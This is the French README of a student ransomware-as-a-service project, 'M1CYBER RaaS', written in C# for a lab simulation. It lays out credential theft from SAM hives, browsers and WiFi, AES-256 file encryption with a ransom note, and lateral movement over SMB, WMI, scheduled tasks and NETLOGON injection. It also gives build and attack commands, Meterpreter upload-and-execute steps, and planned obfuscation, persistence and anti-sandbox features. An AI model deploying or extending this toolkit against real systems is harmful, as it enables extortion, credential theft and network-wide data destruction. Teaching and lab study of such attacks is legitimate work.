<p align="center">
  <h1 align="center">M1CYBER RaaS</h1>
  <p align="center"><strong>Ransomware as a Service — Simulation Pédagogique</strong></p>
  <p align="center">M1 Cybersécurité — DIGISEC 2025</p>
</p>

---

> **AVERTISSEMENT** : Ce projet est destiné **exclusivement** à un usage pédagogique en environnement contrôlé (machines virtuelles isolées). Toute utilisation sur des systèmes réels sans autorisation explicite est **illégale** et engage la seule responsabilité de l'utilisateur.

---

## Présentation

**M1CYBER RaaS** est un rançongiciel complet développé en **C# (.NET Framework)** simulant une infrastructure **Ransomware-as-a-Service** avec accès initial via **Metasploit/Meterpreter**.

### Capacités

| Phase | Description |
|-------|-------------|
| **Vol d'identifiants** | SAM/SYSTEM/SECURITY hives, mots de passe navigateurs (Chrome, Edge), WiFi, cmdkey |
| **Chiffrement** | AES-256-CBC, extension `.M1CYBER`, scan complet du profil utilisateur + partages réseau |
| **Propagation** | Mouvement latéral SMB/WMI/schtasks vers Windows Server 2019 AD |
| **Impact visuel** | Fond d'écran modifié, rançon 67 420€, note `LISEZ_MOI.txt` multi-emplacements |

### Architecture

```
┌──────────────────────────────────────────────────────────────┐
│               KALI LINUX (192.168.32.130)                     │
│  msfvenom → raas_payload.exe  │  Listener :4444              │
│  HTTP server :8080            │  mcs (cross-compilation)      │
└─────────────────────────┬────────────────────────────────────┘
                          │ Host-Only (VMnet1)
          ┌───────────────┼───────────────┐
          ▼               │               ▼
┌─────────────────────┐   │   ┌─────────────────────────────────┐
│   WINDOWS 10        │   │   │   WINDOWS SERVER 2019 (AD)      │
│   192.168.32.140    │   │   │   192.168.32.150                │
│                     │   │   │                                  │
│ 1. raas_payload.exe │   │   │  SMBPropagation ──▶ C$ + WMI    │
│ 2. Launcher.exe ────┼───┼──▶│  Launcher.exe → Ransomware.exe  │
│ 3. Ransomware.exe   │   │   │  *.M1CYBER + LISEZ_MOI.txt      │
│ 4. SMBPropagation   │   │   │                                  │
└─────────────────────┘   │   └─────────────────────────────────┘
```

---

## Caractéristiques techniques

| Composant | Détail |
|-----------|--------|
| **Langage** | C# (Mono mcs, cross-compilé Linux → PE32) |
| **Chiffrement** | AES-256-CBC, IV aléatoire par fichier, padding PKCS#7 |
| **Format binaire** | PE32 console (.NET assembly autonome) |
| **Cible** | Windows 10/11, Windows Server 2019+ |
| **Dépendances cible** | **Aucune** — exécutables autonomes |
| **C&C** | Metasploit reverse_tcp (Meterpreter) |
| **Propagation** | SMB (C$/ADMIN$), WMI, schtasks, service creation, writable shares |
| **Extraction credentials** | SAM dump, SQLite navigateurs, netsh WiFi, cmdkey |

---

## Structure du projet

```
M1CYBER-RaaS/
├── src/
│   ├── Launcher.cs              # Orchestrateur (3 phases)
│   ├── Ransomware.cs            # Chiffrement AES-256 + wallpaper + ransom note
│   ├── CredentialStealer.cs     # Vol d'identifiants (SAM, navigateurs, WiFi)
│   ├── Decryptor.cs             # Restauration des fichiers
│   └── SMBPropagation.cs        # Mouvement latéral (6 vecteurs)
├── tools/
│   ├── build.sh                 # Compilation C# → PE32 .exe
│   ├── attack.sh                # Payload + listener + HTTP
│   ├── deploy.sh                # Guide Meterpreter
│   ├── quicktest.sh             # Vérification rapide
│   └── precheck.sh              # Checklist pré-attaque
├── docs/
│   ├── GUIDE.md                 # Guide pas à pas
│   ├── TECHNICAL.md             # Documentation technique
│   └── ARCHITECTURE.md          # Architecture et flux réseau
├── .gitignore
└── LICENSE
```

---

## Quick Start

```bash
# Installation
git clone https://github.com/Coq-Unijambiste/M1CS-RaaS.git
cd M1CYBER-RaaS
sudo apt install mono-mcs

# Compilation
./tools/build.sh

# Attaque
./tools/attack.sh
```

Puis sur la VM Windows : ouvrir `http://192.168.32.130:8080`, télécharger `raas_payload.exe`, exécuter.

Une fois la session Meterpreter établie :
```
mkdir C:\M1CYBER
upload build/Launcher.exe C:\M1CYBER\
upload build/Ransomware.exe C:\M1CYBER\
upload build/CredentialStealer.exe C:\M1CYBER\
upload build/SMBPropagation.exe C:\M1CYBER\
upload build/Decryptor.exe C:\M1CYBER\
execute -f cmd.exe -a "/c C:\M1CYBER\Launcher.exe" -H
```

**Restauration :** `C:\M1CYBER\Decryptor.exe`

---

## Documentation

- **[GUIDE.md](docs/GUIDE.md)** — Guide complet pas à pas
- **[TECHNICAL.md](docs/TECHNICAL.md)** — Analyse détaillée du code source
- **[ARCHITECTURE.md](docs/ARCHITECTURE.md)** — Flux réseau et mécanismes d'attaque

---

## Flux d'attaque complet

```
1. ACCÈS INITIAL
   msfvenom → raas_payload.exe (reverse_tcp :4444)
   Meterpreter session établie

2. DÉPLOIEMENT (Meterpreter)
   upload *.exe → C:\M1CYBER\
   execute Launcher.exe

3. PHASE 1 — Vol d'identifiants (CredentialStealer.exe)
   SAM/SYSTEM/SECURITY → C:\Windows\Temp\_stolen_creds_M1CYBER\
   Navigateurs (Chrome, Edge) → URLs + usernames
   WiFi, cmdkey, infos système

4. PHASE 2 — Chiffrement (Ransomware.exe)
   Scan récursif profil utilisateur + partages réseau
   AES-256-CBC, extension .M1CYBER
   Wallpaper + LISEZ_MOI.txt multi-emplacements
   Rançon : 67 420 EUR

5. PHASE 3 — Propagation (SMBPropagation.exe)
   6 vecteurs essayés séquentiellement :
   [1] WMI + C$ copy (admin requis)
   [2] SchTasks SYSTEM (admin requis)
   [3] C$ mount direct (admin requis)
   [4] Writable shares enum + remote exec
   [5] Remote service creation (sc create)
   [6] NETLOGON/SYSVOL injection

6. IMPACT SERVEUR
   Launcher.exe → Ransomware.exe sur le serveur
   Chiffrement fichiers serveur + LISEZ_MOI.txt
```

---

## Prérequis Windows (victime)

- **Aucune dépendance logicielle** (exécutables PE32 autonomes)
- Windows Defender, Firewall, UAC désactivés (contexte lab)
- Pour la propagation : compte utilisateur avec droits admin sur le serveur cible

---

## Extensions possibles

- [ ] Chiffrement asymétrique RSA pour la clé
- [ ] Interface C&C HTTP/HTTPS
- [ ] Exfiltration automatique des données
- [ ] Persistance (Registry Run, Scheduled Tasks)
- [ ] Obfuscation (ConfuserEx)
- [ ] Anti-VM / anti-sandbox detection

---

## Licence

MIT — Usage **exclusivement pédagogique**. Voir [LICENSE](LICENSE).

<p align="center">M1 Cybersécurité — DIGISEC 2025</p>
